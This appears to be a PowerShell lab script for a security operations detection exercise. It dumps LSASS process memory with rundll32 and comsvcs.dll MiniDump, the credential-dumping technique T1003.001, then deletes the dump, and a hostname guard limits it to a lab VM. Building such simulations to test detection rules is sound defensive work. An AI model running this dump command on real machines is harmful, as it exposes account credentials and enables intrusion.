<#
.SYNOPSIS
  Dumps LSASS memory with comsvcs.dll MiniDump (a real credential-dumping method).
  MITRE ATT&CK T1003.001 | Detection rule SOC-004

.NOTES
  LAB VM ONLY. Run as Administrator. Use -Cleanup to undo.
  Atomic Red Team equivalent: Invoke-AtomicTest T1003.001 -ShowDetailsBrief
#>
[CmdletBinding()]
param([switch]$Cleanup)
$ErrorActionPreference = 'Continue'

# Safety guard: these scripts perform real attack techniques. They only run on the lab VM.
if ($env:COMPUTERNAME -ne 'SOCLAB-WIN01' -and $env:SOCLAB_ALLOW_SIMULATION -ne 'I-OWN-THIS-LAB-VM') {
    throw "Refusing to run: this is not the lab VM (SOCLAB-WIN01). Never run attack simulations on a machine you do not own."
}
# Microsoft Defender will probably block or quarantine this. That is fine: Sysmon still logs the attempt.
# The dump holds this VM's credentials. It is deleted straight away.
$dump = Join-Path $env:TEMP 'soclab-lsass.dmp'
if ($Cleanup) {
    Remove-Item $dump -Force -ErrorAction SilentlyContinue
    return
}
$lsassPid = (Get-Process lsass).Id
rundll32.exe C:\Windows\System32\comsvcs.dll, MiniDump $lsassPid $dump full
Start-Sleep -Seconds 3
Remove-Item $dump -Force -ErrorAction SilentlyContinue
